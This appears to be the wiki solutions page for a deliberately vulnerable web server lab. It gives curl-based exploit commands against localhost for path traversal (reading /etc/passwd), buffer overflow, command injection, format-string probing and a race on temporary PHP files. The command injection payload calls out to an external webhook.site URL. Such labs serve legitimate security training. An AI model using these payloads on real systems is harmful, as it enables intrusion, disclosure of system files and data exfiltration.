Welcome to the damn-vulnerable-web-server wiki!

## ### Solutions

### Path Traversal

```
curl --path-as-is "http://127.0.0.1:8081/../../../../../../../etc/passwd"
```

### Buffer Overflow

```
curl --path-as-is "http://127.0.0.1:8081/$(python3 -c 'print("A"*300)')"
```

### Command Injection 

```
example request
curl "http://127.0.0.1:8081/logs?filter=200"
```

```
command injection payload
`curl "http://127.0.0.1:8081/logs?filter=foobar%20/tmp/server.log;curl%20https://webhook.site/d5e64a1e-9c6c-4891-ae79-a79e7e9012bd%20&&%20cat"

```

### Format String Attack 

```
curl "http://127.0.0.1:8081/echo.php?input=%p%p%p"
```

### Insecure Temp File Creation 

```
curl -i http://127.0.0.1:8081/echo.php`
```

check /tmp folder to when php file is created, this can be modified
```
while true; do php_file=$(ls /tmp/php_script_*.php 2>/dev/null); if [ -n "$php_file" ]; then cat "$php_file"; break; fi; sleep 1; done
```